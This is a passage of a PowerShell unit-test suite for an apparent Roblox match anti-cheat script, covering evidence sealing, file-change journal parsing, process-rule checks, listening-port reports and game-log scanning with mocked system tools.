    $src = Join-Path $sandbox 'cpbad'; New-Item -ItemType Directory $src -Force | Out-Null; Set-Content (Join-Path $src 'a.txt') 'a'; Set-Content (Join-Path $src 'b.txt') 'b'; $l = [IO.File]::Open((Join-Path $src 'b.txt'), 'Open', 'Read', 'None')
    try { $r = Copy-ArtifactDir 'Test' $src (Join-Path $sandbox 'cpbad_out') } finally { $l.Dispose() }
    $c = $global:Collectors['Package step: copy of Test']; $r -match '^PART' -and $c.State -eq 'Partially Completed' -and $c.Detail -match 'b\.txt' -and (Outcome) -eq 'INCOMPLETE' }

function New-SealedZip([string]$name) {
    $d = Join-Path $sandbox $name; New-Item -ItemType Directory $d -Force | Out-Null; Set-Content (Join-Path $d 'a.txt') 'one'; Set-Content (Join-Path $d 'b.txt') 'two'; $global:FindingsZip = Join-Path $sandbox ($name + '.zip')
    Add-FilesToZip $global:FindingsZip $d (Get-ChildItem $d -File); $global:StartSealHash = New-ZipSeal $global:FindingsZip 'START_SEAL.txt' 'START SEAL'; $w = Join-Path $sandbox ($name + '_work'); New-Item -ItemType Directory $w -Force | Out-Null; return $w
}
function Get-Titles { @($global:Findings | ForEach-Object { $_.Title }) -join '|' }
T executed seal 'untouched start files pass, and the seal is the one shown on camera' {
    $w = New-SealedZip 'seal1'; Invoke-StartSealRecheck $w; $sha = (Get-ZipEntryHashes $global:FindingsZip)['START_SEAL.txt']; $global:Findings.Count -eq 0 -and $sha -eq $global:StartSealHash -and $global:Recheck.Changed -eq 0 }
T executed seal 'a changed start file is found' {
    $w = New-SealedZip 'seal2'; $z = [System.IO.Compression.ZipFile]::Open($global:FindingsZip, 'Update'); try { $z.GetEntry('a.txt').Delete(); $o = $z.CreateEntry('a.txt').Open(); $o.Write([byte[]](65, 66), 0, 2); $o.Dispose() } finally { $z.Dispose() }
    Invoke-StartSealRecheck $w; (Get-Titles) -match 'no longer match the start seal' }
T executed seal 'a start file AND its seal rewritten together are still found, because the seal is no longer the one shown on camera' {
    $w = New-SealedZip 'seal3'; $z = [System.IO.Compression.ZipFile]::Open($global:FindingsZip, 'Update'); try { $z.GetEntry('a.txt').Delete(); $o = $z.CreateEntry('a.txt').Open(); $o.Write([byte[]](65, 66), 0, 2); $o.Dispose() } finally { $z.Dispose() }
    [void](New-ZipSeal $global:FindingsZip 'START_SEAL.txt' 'START SEAL'); Invoke-StartSealRecheck $w; (Get-Titles) -match 'no longer match the start seal' -and (Get-Content (Join-Path $w '00_START_SEAL_RECHECK.txt') -Raw) -match 'NOT the one shown on camera' }
T executed seal 'the zip from the start being gone is a finding and a gap' {
    $w = New-SealedZip 'seal4'; Remove-Item -LiteralPath $global:FindingsZip; Invoke-StartSealRecheck $w; (Get-Titles) -match 'was gone when the match had ended' -and (Outcome) -eq 'INCOMPLETE' }

$script:usnQ = @('Journalkennung            : 0x01d9aa11bb22cc33', 'Erster USN                : 0x0000000000000400', 'Naechste USN              : 0x0000000000009000')
T executed journal 'the state of the file-change journal is read in another Windows language, and "not active" is told apart from "not allowed"' {
    function fsutil { $global:LASTEXITCODE = 0; $script:usnQ }; $ok = Get-UsnState; function fsutil { $global:LASTEXITCODE = 1; 'Fehler 1179: Das Journal ist nicht aktiv.' }; $off = Get-UsnState; function fsutil { $global:LASTEXITCODE = 1; 'Fehler 5: Zugriff verweigert' }; $no = Get-UsnState
    $ok.Ok -and $ok.Id -eq '0x01d9aa11bb22cc33' -and $ok.Next -eq '0x0000000000009000' -and $off.Off -and -not $off.Ok -and -not $no.Off -and -not $no.Ok }
$script:usnRows = @(
    '0x0000000000001000,"cheat.exe",18,0x00000100,"Datei erstellen","24.12.2026 01:00:00",0x20,"Archiv",0x1,0x2,0x0,0x0,3,0,60'
    '0x0000000000001100,"cheat.exe",18,0x00000200,"Datei loeschen | Schliessen","24.12.2026 01:00:09",0x20,"Archiv",0x1,0x2,0x0,0x0,3,0,60'
    '0x0000000000001200,"__PSScriptPolicyTest_ab.ps1",50,0x00000100,"Datei erstellen","24.12.2026 01:00:10",0x20,"Archiv",0x1,0x2,0x0,0x0,3,0,60'
    '0x0000000000001300,"__PSScriptPolicyTest_ab.ps1",50,0x00000200,"Datei loeschen","24.12.2026 01:00:10",0x20,"Archiv",0x1,0x2,0x0,0x0,3,0,60'
    '0x0000000000001400,"notes.txt",18,0x00000100,"Datei erstellen","24.12.2026 01:00:11",0x20,"Archiv",0x1,0x2,0x0,0x0,3,0,60')
T executed journal 'journal lines in another language are understood by their numbers' {
    $r = ConvertFrom-UsnLine $script:usnRows[1]; $t = ConvertFrom-UsnLine $script:usnRows[4]; $r.Name -eq 'cheat.exe' -and $r.Gone -and -not $r.Made -and $r.Usn -eq 0x1100 -and $r.What -eq 'deleted' -and $null -eq $t }
T executed journal 'a program made and deleted during the match is listed; before the match and PowerShell''s own test file are not' {
    $rows = @($script:usnRows | ForEach-Object { ConvertFrom-UsnLine $_ }); $global:SnapStart = @{ Usn = '0x0000000000000f00' }; $global:SnapEnd = @{ Usn = '0x0000000000009000' }; $in = @(Get-ShortLivedFiles $rows); $global:SnapStart = @{ Usn = '0x0000000000002000' }; $out = @(Get-ShortLivedFiles $rows)
    ($in -join '|') -eq 'cheat.exe' -and $out.Count -eq 0 }
T executed journal 'the journal of this session is read once, and a journal that cannot be read is a gap' {
    $global:SessionUsn = '0x0000000000000500'; $global:SnapStart = @{ Usn = '0x0000000000000f00' }; $script:jr = 0
    function fsutil { if ($args[1] -eq 'queryjournal') { $global:LASTEXITCODE = 0; return $script:usnQ }; $global:LASTEXITCODE = $script:jr; if ($script:jr) { 'Fehler 5: Zugriff verweigert' } else { $script:usnRows } }
    $n = @(Get-SessionFileRecords).Count; $s1 = Outcome; $script:jr = 1; $bad = @(Get-SessionFileRecords).Count; $n -eq 4 -and $s1 -eq 'CLEAN' -and $bad -eq 0 -and (Outcome) -eq 'INCOMPLETE' }

T executed allowlist 'every entry of an allowlist with several programs is read' {
    $p = Join-Path $sandbox 'rec_allowlist.json'; [IO.File]::WriteAllText($p, (ConvertTo-Json @(@{ Name = 'A'; Path = 'C:\a.exe'; Sha256 = ('a' * 64); Reason = 'r' }, @{ Name = 'B'; Path = 'C:\b.exe'; Signer = 'S'; Reason = 'r' }, @{ Name = 'C'; Path = 'C:\c.exe'; Reason = 'r' })))
    $r = Read-Allowlist $p; $r.Entries.Count -eq 2 -and $r.Problems.Count -eq 1 -and $r.Entries[1].Signer -eq 'S' }

T executed refresh 'when the result changes at the end, every report that shows it says the same' {
    $w = Join-Path $sandbox 'refresh'; New-Item -ItemType Directory $w -Force | Out-Null
    Set-Content (Join-Path $w 'FINAL_OUTCOME.txt') @(Get-FinalOutcomeLines) -Encoding UTF8
    Set-Content (Join-Path $w 'flags.txt') (@(Get-ResultBlockLines) + @('head') + @(Get-OutcomeSectionLines 0) + @(' EVIDENCE RULES:', 'tail')) -Encoding UTF8
    Set-Content (Join-Path $w '00_FLAGS_SUMMARY.txt') (@('top') + @(Get-SummaryStatusLines) + @(' Tier            : 2', 'tail')) -Encoding UTF8
    Set-Content (Join-Path $w '00_REPORT.html') @('<h1>x</h1>', (Get-HtmlResultLine), '<div class="card mu">Everything here was measured', '</html>') -Encoding UTF8
    Set-Collector 'Package step: something' 'Failed' 'boom'; Update-FinalOutcomeFiles $w
    $ok = $true; foreach ($f in 'FINAL_OUTCOME.txt', 'flags.txt', '00_FLAGS_SUMMARY.txt', '00_REPORT.html') { $t = Get-Content (Join-Path $w $f) -Raw; if ($t -cnotmatch 'INCOMPLETE' -or $t -cmatch 'RESULT: COMPLIANT|OUTCOME: CLEAN|Outcome   : CLEAN|CHANGED WHILE') { $ok = $false; $script:why = $f } }
    $ok -and (Get-Content (Join-Path $w 'flags.txt') -Raw) -match 'tail' -and (Get-Content (Join-Path $w '00_REPORT.html') -Raw) -match '</html>' }
T executed refresh 'when the findings zip cannot be written the reports go into a second zip, and the result says so' {
    $w = Join-Path $sandbox 'pkg2'; New-Item -ItemType Directory $w -Force | Out-Null; Set-Content (Join-Path $w 'FINAL_OUTCOME.txt') @(Get-FinalOutcomeLines) -Encoding UTF8; Set-Content (Join-Path $w 'x.txt') 'x'
    $global:FindingsZip = Join-Path $sandbox 'FINDINGS-1.zip'; Set-Content $global:FindingsZip 'not a zip'; function Write-Manifest {}; $script:adds = 0
    function Add-FilesToZip($zip, $root, $files) { $script:adds++; if ($zip -notlike '*-REPORTS.zip') { throw 'in use' }; $script:packed = @($files | ForEach-Object { $_.Name }) }
    $z = Save-PackageZip $w $sandbox '1'; $z -like '*-REPORTS.zip' -and $global:FindingsZip -eq $z -and $script:packed -contains 'x.txt' -and (Get-Content (Join-Path $w 'FINAL_OUTCOME.txt') -Raw) -match 'INCOMPLETE' }
T executed refresh 'when the Desktop cannot be used, another folder is used and the player is told where' {
    $keep = $env:PUBLIC; $global:AcFolder = $null; $env:PUBLIC = Join-Path $sandbox 'public'; New-Item -ItemType Directory $env:PUBLIC -Force | Out-Null
    $src = @($top | Where-Object { $_.Name -eq 'Get-AcFolder' })[0].Body.GetScriptBlock().ToString() -replace '\[string\]\[Environment\]::GetFolderPath\(''Desktop''\)', '''Z:\no such place'''; Set-Item 'function:local:Get-AcFolder' ([scriptblock]::Create($src))
    try { $f = Get-AcFolder; $f -eq (Join-Path $env:PUBLIC 'AC-FINDINGS') -and (Test-Path -LiteralPath $f) -and @(Get-ChildItem -LiteralPath $f).Count -eq 0 -and (Get-AcPlace) -match 'public' -and ($global:TestNotes -join ' ') -match 'Desktop could not be used' } finally { $env:PUBLIC = $keep; $global:AcFolder = $null } }

function New-Snap([hashtable]$More = @{}) { $s = @{ Label = 'x'; Time = Get-Date; Drivers = @{}; Services = @{}; Pnp = @{}; Pf = @{}; Run = @{}; Tasks = @{}; Certs = @{}; Hosts = 'h'; Displays = 1; VDesk = 1; Procs = @{}; ProcList = @(); Usn = $null; Vpn = @{}; Failed = @(); WinHttpProxy = 'a'; UserProxy = 'b' }; foreach ($k in $More.Keys) { $s[$k] = $More[$k] }; return $s }
T executed snapshots 'a list that could not be read is named as not compared instead of looking like changes' {
    $o = Compare-Snapshots (New-Snap @{ Failed = @('services') }) (New-Snap @{ Services = @{ A = 'a'; B = 'b' } }); $global:Findings.Count -eq 0 -and ($o -join ' ') -match 'NOT COMPARED.*services' -and (Outcome) -eq 'INCOMPLETE' }
T executed snapshots 'the oldest Prefetch files leaving a full folder is normal, a recent one leaving is not' {
    $now = Get-Date; $full = @{}; foreach ($i in 1..1000) { $full["P$i.pf"] = $now.AddHours(-$i) }; $old = $full.Clone(); foreach ($i in 990..1000) { $old.Remove("P$i.pf") }; $rec = $full.Clone(); $rec.Remove('P1.pf')
    [void](Compare-Snapshots (New-Snap @{ Pf = $full }) (New-Snap @{ Pf = $old })); $a = $global:Findings.Count; [void](Compare-Snapshots (New-Snap @{ Pf = $full }) (New-Snap @{ Pf = $rec })); $a -eq 0 -and (Get-Titles) -match 'Prefetch file\(s\) present at the start are missing' }
T executed snapshots 'a startup entry that points to something else at the end is found' {
    [void](Compare-Snapshots (New-Snap @{ Run = @{ 'k|a' = 'C:\good.exe' } }) (New-Snap @{ Run = @{ 'k|a' = 'C:\other.exe' } })); (Get-Titles) -match 'points to something else at the end' }

function New-ErRec([int]$id, [long]$rid, [string]$log, [datetime]$at, [hashtable]$more = @{}) { $r = @{ EventId = $id; RecordId = $rid; LogName = $log; Log = ''; Provider = ''; Computer = 'PC1'; Time = $at; TimeUtc = $at.ToUniversalTime(); Conflict = $false }; foreach ($k in $more.Keys) { $r[$k] = $more[$k] }; return [PSCustomObject]$r }
T executed recheck 'a computer name that Windows cut to 15 characters is the same PC; another name is not' {
    (Test-SameComputer 'LONGCOMPUTERNAME-01.home' 'LONGCOMPUTERNAM') -and (Test-SameComputer 'pc1' 'PC1') -and -not (Test-SameComputer 'PC2' 'PC1') -and -not (Test-SameComputer 'LONGCOMPUTERXXX-01' 'LONGCOMPUTERNAM') }
T executed recheck 'a record is only confirmed by its own log, number and event' {
    $t = Get-Date; $global:LogAccess = @{}; $scm = @{ Provider = 'Service Control Manager' }; $recs = @((New-ErRec 7045 10 'System' $t $scm), (New-ErRec 1102 11 'Security' $t), (New-ErRec 7045 12 'System' $t @{ Provider = 'Someone Else' }), (New-ErRec 7045 13 'System' $t)); $ref = { param($l, $e, $r) [PSCustomObject]@{ Log = $l; EventId = $e; RecordId = $r } }
    $ok = Get-RecordVerdict (& $ref 'System' 7045 10) 10 $recs $t 'PC1'; $ev = Get-RecordVerdict (& $ref 'System' 7040 10) 10 $recs $t 'PC1'; $oth = Get-RecordVerdict (& $ref 'System' 1102 11) 11 $recs $t 'PC1'; $pc = Get-RecordVerdict (& $ref 'System' 7045 10) 10 $recs $t 'OTHER'; $src = Get-RecordVerdict (& $ref 'System' 7045 12) 12 $recs $t 'PC1'; $nosrc = Get-RecordVerdict (& $ref 'System' 7045 13) 13 $recs $t 'PC1'
    $ok.Status -eq 'Validated' -and $ev.Status -eq 'Disagree' -and $oth.Status -eq 'Unavailable' -and $pc.Status -eq 'Disagree' -and $src.Status -eq 'Disagree' -and $nosrc.Status -eq 'Incomplete' }
T executed recheck 'a program is confirmed by number, start time and file together, and a finding about two programs is not called contradicted' {
    $t = [datetime]'2026-12-24 01:02:03'; $reg = @([PSCustomObject]@{ PID = 50; Start = $t; Path = 'C:\a\x.exe' }); $good = Get-ProcessEvidence 50 '2026-12-24 01:02:03' @('C:\a\x.exe') $reg; $late = Get-ProcessEvidence 50 '2026-12-24 01:09:03' @('C:\a\x.exe') $reg; $num = Get-ProcessEvidence 50 '' @() $reg
    $global:LogEvCheck = @{}; $global:EvidenceHashesUsed = 0; $global:EvidenceHashBudget = 5; $global:EventRecords = @(); $global:ProcRegistry = @{ a = $reg[0]; b = [PSCustomObject]@{ PID = 60; Start = $t.AddMinutes(1); Path = 'C:\b\y.exe' } }
    $e = Get-FindingEvidence ([PSCustomObject]@{ Id = 'F1'; Area = 'A'; Title = 'two programs'; Detail = 'PID 50 started 2026-12-24 01:02:03 opened PID 60 started 2026-12-24 01:03:03'; Time = $t })
    $good.Status -eq 'Validated' -and $late.Status -eq 'Disagree' -and $num.Status -eq 'Indirect' -and @($e.Items | Where-Object { $_.Status -eq 'Disagree' }).Count -eq 0 -and @($e.Items).Count -eq 2 }

function New-GProc([int]$id, [int]$parent, [string]$name, [string]$path, [int]$sec) { [PSCustomObject]@{ Kind = 'PROC'; Time = $script:gm.AddSeconds($sec); PID = $id; PPID = $parent; Name = $name; Path = $path; Detail = ''; Sig = ''; Signer = ''; Sha256 = '' } }
function New-SProc([int]$id, [int]$parent, [string]$name, [string]$path, [string]$pn = '') { [PSCustomObject]@{ PID = $id; PPID = $parent; Name = $name; Path = $path; ParentName = $pn } }
$script:gm = Get-Date
function Use-Guard($log, $procs) {
    $script:gm = (Get-Date).AddMinutes(-5); $global:MatchStart = $script:gm.AddSeconds(-30); $global:RuleStart = $global:MatchStart; $global:MatchEnd = Get-Date; $global:SnapStart = @{ ProcList = @($procs) }; $global:GuardLog = @(& $log)
}
$script:gverdict = { param($n, $p) $w = ($p -like 'C:\Windows\*'); $k = ($p -match 'Discord|Roblox'); [PSCustomObject]@{ Class = $(if ($w) { 'Windows' } elseif ($k) { 'Discord' } else { 'Other' }); Verified = ($w -or $k); Unreadable = $false; Mismatch = $false; Reason = 'r'; Location = $(if ($w) { 'Windows' } else { 'User' }); Path = $p; Spare = $false; Cn = ''; Status = 'Valid' } }
T executed guardlog 'a program that the player opened from the desktop, also through a command window, breaks the allowed-programs rule' {
    function Get-ProcessAuditEvents {}; function Get-ProcVerdict($n, $p) { & $script:gverdict $n $p }; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    Use-Guard { New-GProc 901 100 'cmd.exe' 'C:\Windows\System32\cmd.exe' 1; New-GProc 902 901 'tool.exe' 'D:\t\tool.exe' 2 } @((New-SProc 100 1 'explorer.exe' 'C:\Windows\explorer.exe'))
    Convert-GuardLog; @($global:Findings | Where-Object { $_.Kind -eq 'RULE' -and $_.Area -eq 'AllowedPrograms' -and $_.Detail -match 'tool\.exe' }).Count -eq 1 }
T executed guardlog 'a command window started by a scheduled task or service is not the player opening a program' {
    function Get-ProcessAuditEvents {}; function Get-ProcVerdict($n, $p) { & $script:gverdict $n $p }; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    Use-Guard { New-GProc 901 200 'cmd.exe' 'C:\Windows\System32\cmd.exe' 1; New-GProc 902 901 'upd.exe' 'D:\t\upd.exe' 2 } @((New-SProc 200 1 'svchost.exe' 'C:\Windows\System32\svchost.exe'))
    Convert-GuardLog; @($global:Findings | Where-Object { $_.Kind -eq 'RULE' }).Count -eq 0 }
T executed guardlog 'a process number that Windows hands out again does not make a player''s program one of this script''s own' {
    function Get-ProcessAuditEvents {}; function Get-ProcVerdict($n, $p) { & $script:gverdict $n $p }; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    Use-Guard { New-GProc 911 $PID 'netsh.exe' 'C:\Windows\System32\netsh.exe' 1; New-GProc 911 100 'cmd.exe' 'C:\Windows\System32\cmd.exe' 60; New-GProc 912 911 'tool.exe' 'D:\t\tool.exe' 61 } @((New-SProc 100 1 'explorer.exe' 'C:\Windows\explorer.exe'))
    Convert-GuardLog; @($global:Findings | Where-Object { $_.Kind -eq 'RULE' -and $_.Detail -match 'tool\.exe' }).Count -eq 1 }
T executed guardlog 'a helper of an allowed program that was already open is no rule break, and an unknown program it starts is' {
    function Get-ProcessAuditEvents {}; function Get-ProcVerdict($n, $p) { & $script:gverdict $n $p }; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    Use-Guard { New-GProc 921 300 'helper.exe' 'C:\Windows\System32\helper.exe' 1; New-GProc 922 300 'dl.exe' 'D:\t\dl.exe' 2 } @((New-SProc 300 100 'Discord.exe' 'C:\Users\a\Discord\Discord.exe'))
    Convert-GuardLog; $r = @($global:Findings | Where-Object { $_.Kind -eq 'RULE' }); $r.Count -eq 1 -and $r[0].Detail -match 'dl\.exe' }
T executed guardlog 'no recorded program start at all means the allowed-programs rule was not measured' {
    function Get-ProcessAuditEvents {}; $global:SnapStart = $null; $global:GuardLog = @(); $global:MatchStart = (Get-Date).AddMinutes(-5); $global:MatchEnd = Get-Date; $global:RuleChecked = @{}; foreach ($k in $global:RuleDefs.Keys) { $global:RuleChecked[$k] = $true }
    Convert-GuardLog; -not $global:RuleChecked['AllowedPrograms'] -and (Outcome) -eq 'INCOMPLETE' }

T static restart 'values from an earlier run in the same window are cleared at the start' {
    $lines = @($source -split "`n"); $at = 0; for ($i = 0; $i -lt $lines.Count; $i++) { if ($lines[$i] -match '^\$global:FindingsZip = \$null') { $at = $i; break } }; $blk = ($lines[$at..($at + 6)] -join "`n")
    $at -gt 0 -and @('FindingsZip', 'StartSealHash', 'UnpackedFolder', 'AcFolder', 'SessionUsn', 'MatchRobloxPids', 'StrapRemoved' | Where-Object { $blk -notmatch ('\$global:' + $_ + ' = ') }).Count -eq 0 }

# ===================== live guard, trace, audit setting, undo list, Roblox logs =====================
function New-EndingAsync { $a = [PSCustomObject]@{}; $a | Add-Member ScriptProperty IsCompleted { $global:Polls++; $global:Polls -ge 2 }; return $a }
function Stop-FakeGuard([scriptblock]$More) { Set-FakeGuard (New-EndingAsync); . $More; $global:Collectors = [ordered]@{}; $global:Polls = 0; Stop-SessionGuard }
T executed watch 'a minute of the match that nobody watched is a gap; the same pause before the match is only shown' {
    $n = Get-Date; $global:MatchStart = $n.AddMinutes(-20); $global:MatchEnd = $n; $global:RuleChecked = @{}
    Stop-FakeGuard { [void]$global:GuardCtl.Gaps.Add(@($n.AddMinutes(-40), $n.AddMinutes(-30))) }; $before = $global:Collectors.Contains('Session monitoring')
    Stop-FakeGuard { [void]$global:GuardCtl.Gaps.Add(@($n.AddMinutes(-10), $n.AddMinutes(-8.5))) }
    -not $before -and $global:Collectors['Session monitoring'].State -eq 'Failed' -and (Outcome) -eq 'INCOMPLETE' -and (Get-Titles) -match 'did not run for 20 seconds' }
T executed watch 'when the screens could never be counted during the run, the one-display rule is not called checked' {
    $global:RuleChecked = @{ Display = $true }; Stop-FakeGuard { $global:GuardCtl.Checks = 0; $global:GuardCtl.Started = (Get-Date).AddMinutes(-5) }
    $global:Collectors['Session monitoring'].State -eq 'Failed' -and -not $global:RuleChecked.ContainsKey('Display') -and (Outcome) -eq 'INCOMPLETE' }
T executed watch 'looks at the programs with access to Roblox: all failed is a gap, one failed is a note' {
    Stop-FakeGuard { $global:GuardCtl.HandleRuns = 4; $global:GuardCtl.HandleFails = 1; $global:GuardCtl.HandleWhy = 'x' }; $one = $global:Collectors.Count
    Stop-FakeGuard { $global:GuardCtl.HandleRuns = 4; $global:GuardCtl.HandleFails = 4; $global:GuardCtl.HandleWhy = 'x' }
    $one -eq 0 -and $global:TestNotes.Count -ge 2 -and (Outcome) -eq 'INCOMPLETE' }
T static watch 'an earlier run''s changes are undone before new ones are made, and the trace is compared when the list of program starts is complete' {
    $a = $source.IndexOf("`nRestore-LeftoverChanges`n"); $b = $source.IndexOf("`nif (`$global:FullChecks) { Enable-ProcessAudit }`n"); $c = $source.IndexOf("`n    Convert-GuardLog`n"); $d = $source.IndexOf("`n    Test-EtwAgainstGuard`n")
    $a -gt 0 -and $b -gt $a -and $c -gt 0 -and $d -gt $c -and $source -match 'More than one display was active when the match started' }

T executed access 'a program that is still there and unknown counts; one that closed at once, or a part of Windows that cannot be read, is only shown' {
    function Add-AccessObservation {}; function Get-AccessText { 'read' }; function Get-RecognisedTool {}; function Get-ImagePathById { '' }; function Test-ProcessThere { $script:there }
    function Get-ProcVerdict($n, $p, $i) { [PSCustomObject]@{ Class = $(if ($n -match 'svc') { 'Windows' } else { 'Unverified' }); Verified = $false; Reason = 'r' } }
    $script:there = $false; Report-HandleHit 900 1 '0x10' '' ''; $script:there = $true; Report-HandleHit 901 1 '0x10' '' ''; Report-HandleHit 902 1 '0x10' 'svc.exe' 'C:\Windows\svc.exe'; Report-HandleHit 903 1 '0x10' 'tool.exe' 'D:\tool.exe'
    (@($global:Findings | ForEach-Object { (Get-FindingInfo $_).Pri }) -join ',') -eq '2,1,2,1' }
T executed listen 'a server is judged by who can reach it, who made it and whether it is a web page' {
    function Test-PortOwner { $true }; function Test-LocalPortHttp { $script:web }; $script:web = $null
    function Get-ProcVerdict($n, $p, $i) { [PSCustomObject]@{ Class = $(if ($n -eq 'win.exe') { 'Windows' } else { 'Signed' }); Verified = ($n -match 'win|sig'); Unreadable = ($n -eq 'shy.exe'); Reason = 'r' } }
    Report-ListenEntry '0.0.0.0' 1 11 'win.exe' 'x'; $none = $global:Findings.Count
    Report-ListenEntry '127.0.0.1' 2 12 'sig.exe' 'x'; Report-ListenEntry '0.0.0.0' 3 12 'sig.exe' 'x'; Report-ListenEntry '0.0.0.0' 4 13 'shy.exe' 'x'; Report-ListenEntry '::' 5 14 'bad.exe' 'x'; Report-ListenEntry '::1' 6 14 'bad.exe' 'x'; $script:web = 'HTTP/1.0 200 OK'; Report-ListenEntry '0.0.0.0' 7 14 'bad.exe' 'x'
    $p = (@($global:Findings | ForEach-Object { (Get-FindingInfo $_).Pri }) -join ','); $none -eq 0 -and $p -match '^[23],[23],2,2,1,1$' -and $global:Findings[5].Title -match 'web page that other devices can open' }
T executed listen 'every address is looked at, once for each program and port, and a port whose program has closed is named' {
    $global:EnableForensics = $true; $script:seen = @(); function Get-ProcTable { [PSCustomObject]@{ PID = 10; Name = 'a.exe'; Path = 'D:\a.exe' } }; function Report-ListenEntry($a, $p, $i, $n) { $script:seen += ('{0}:{1}' -f $a, $p) }; function Test-ProcessThere { $false }
    function Get-NetTCPConnection { foreach ($x in @('127.0.0.1', 80, 10), @('0.0.0.0', 80, 10), @('::1', 81, 10), @('0.0.0.0', 99, 4444)) { [PSCustomObject]@{ LocalAddress = $x[0]; LocalPort = $x[1]; OwningProcess = $x[2] } } }
    Scan-Localhost 'X'; ($script:seen -join ' ') -eq '0.0.0.0:80 ::1:81' -and (Get-Titles) -match 'still open although the program that opened it has closed' }
T executed listen 'the question for a web page goes to the right address and reads the title' {
    $l = New-Object System.Net.Sockets.TcpListener ([System.Net.IPAddress]::Loopback), 0; $l.Start(); $port = $l.LocalEndpoint.Port
    $w = [powershell]::Create().AddScript({ param($l) $c = $l.AcceptTcpClient(); $s = $c.GetStream(); $b = New-Object byte[] 500; [void]$s.Read($b, 0, 500); $o = [Text.Encoding]::ASCII.GetBytes("HTTP/1.0 200 OK`r`n`r`n<title>My Radar</title>"); $s.Write($o, 0, $o.Length); $c.Close() }).AddArgument($l); [void]$w.BeginInvoke()
    try { (Test-LocalPortHttp $port '0.0.0.0') -eq "HTTP/1.0 200 OK title 'My Radar'" } finally { $l.Stop(); $w.Dispose() } }
T executed display 'the check for one screen stops waiting after its limit, says so, and confirms nothing' {
    $global:NativeOk = $false; $global:DisplayLockedAt = $null; $script:mins = 0; function Get-ActiveDisplayCount { 2 }; function Get-MonitorNames {}; function Get-Date { $script:mins++; [datetime]::Now.AddMinutes($script:mins) }
    Assert-SingleDisplay 5; $null -eq $global:DisplayLockedAt -and ($global:TestNotes -join ' ') -match '2 displays were still connected when the display check gave up' }

function New-RobloxLogs([hashtable]$Files) {
    $r = Join-Path $sandbox ('rl' + [guid]::NewGuid().ToString('N').Substring(0, 6)); $d = Join-Path $r 'Roblox\logs'; New-Item -ItemType Directory $d -Force | Out-Null
    foreach ($k in $Files.Keys) { $p = Join-Path $d $k; [System.IO.File]::WriteAllText($p, [string]$Files[$k][1]); [System.IO.File]::SetCreationTime($p, $Files[$k][0]); [System.IO.File]::SetLastWriteTime($p, $Files[$k][0]) }
    return $r
}
T executed robloxlog 'the game''s own log is read from its first line to its last, also when smaller logs are newer' {
    $n = Get-Date; $global:SessionStart = $n.AddMinutes(-60); $global:RobloxUserId = ''; $at = $n.AddMinutes(-30).ToUniversalTime(); $line = $at.ToString('yyyy-MM-ddTHH:mm:ss') + '.135Z,{0}.5,6f98,6,Warning [FLog::X] something hooked {0} times'
    $big = "$($at.ToString('yyyy-MM-ddTHH:mm:ss')).001Z,0.1,6f98,6 [FLog::Net] userId: 123456789`n" + (('x' * 120 + "`n") * 45000) + ($line -f 1) + "`n" + ($line -f 2) + "`n" + 'the last line was hooked and has no end'
    $f = @{ '0.1_20261224T010203Z_Player_AAAAA_last.log' = @($n.AddMinutes(-20), $big); '0.1_20261224T010203Z_Studio_BBBBB_last.log' = @($n, 'dll injected') }; foreach ($i in 1..4) { $f["0.1_20261224T010203Z_Player_S$i`_last.log"] = @($n.AddMinutes(-$i), 'start') }
    $keep = $env:LOCALAPPDATA; $env:LOCALAPPDATA = New-RobloxLogs $f; try { Scan-RobloxLogs 'END-OF-MATCH' } finally { $env:LOCALAPPDATA = $keep }
    $h = @($global:Findings); $global:RobloxUserId -eq '123456789' -and $h.Count -eq 2 -and [math]::Abs(($h[0].Time - $n.AddMinutes(-30)).TotalSeconds) -lt 2 -and $h[1].Detail -match 'the last line was hooked' -and (Get-Titles) -match 'an injection / tamper word' }
T executed robloxlog 'a game that ran and left no log is a gap; no log when Roblox did not run is not' {
    $global:RobloxUserId = '5'; $keep = $env:LOCALAPPDATA; $env:LOCALAPPDATA = New-RobloxLogs @{ '0.1_20261224T010203Z_Player_OLD_last.log' = @((Get-Date).AddDays(-3), ('old ' * 9000)) }
    try { $global:MatchRobloxPids = @(); $global:StepName = 'Scan-RobloxLogs (END-OF-MATCH)'; Scan-RobloxLogs 'END-OF-MATCH'; $a = Outcome; $global:MatchRobloxPids = @(77); Scan-RobloxLogs 'END-OF-MATCH'; $a -eq 'CLEAN' -and (Outcome) -eq 'INCOMPLETE' } finally { $env:LOCALAPPDATA = $keep; $global:StepName = ''; $global:MatchRobloxPids = @() } }
T executed robloxlog 'a line that repeats with other numbers is one line, and what is left out is counted' {
    $global:SessionStart = (Get-Date).AddHours(-1); $global:RobloxUserId = '5'; $txt = (1..40 | ForEach-Object { "2026-12-24T05:15:54.135Z,$_.5,6f98,6 [A] hooked $_" }) + ('a', 'b', 'c', 'd', 'e', 'f', 'g', 'h' | ForEach-Object { "2026-12-24T05:15:54.135Z,1.5,6f98,6 [A] hooked by $_" })
    $keep = $env:LOCALAPPDATA; $env:LOCALAPPDATA = New-RobloxLogs @{ 'x_Player_1_last.log' = @((Get-Date), ($txt -join "`n")) }; try { Scan-RobloxLogs 'END-OF-MATCH' } finally { $env:LOCALAPPDATA = $keep }
    $global:Findings.Count -eq 6 -and $global:Findings[0].Detail -match 'and 3 more line\(s\) like it' }

T executed tracing 'a trace that cannot start is shown in the scan health and is no gap' {
    function logman { $global:LASTEXITCODE = 5; 'no' }; $global:AllowEtwTrace = $true; $global:EtwStarted = $false; Start-EtwTrace
    $global:Collectors['Extra program trace (ETW)'].State -eq 'Unavailable' -and -not $global:EtwStarted -and (Outcome) -eq 'CLEAN' }
T executed tracing 'a trace that something else stopped before the end is a finding' {
    function logman { $global:LASTEXITCODE = -2144337918 }; function Read-EtwStarts {}; $global:EtwName = 'RecEtw_1_abcdef'; $global:EtwStarted = $true; $global:EtwFile = Join-Path $sandbox 'trace.etl'; [System.IO.File]::WriteAllText($global:EtwFile, 'x')
    $d = Join-Path $sandbox 'tracedir'; New-Item -ItemType Directory $d -Force | Out-Null; Stop-EtwTrace $d; $global:EtwFile = $null
    (Get-Titles) -match 'trace of this script had been stopped by something else' -and -not $global:EtwStarted -and $global:Collectors['Extra program trace (ETW)'].State -eq 'Completed' }
T executed tracing 'program starts are read with name, number and time' {
    function ConvertTo-DosPath($p) { $p -replace '^\\Device\\HarddiskVolume3', 'C:' }
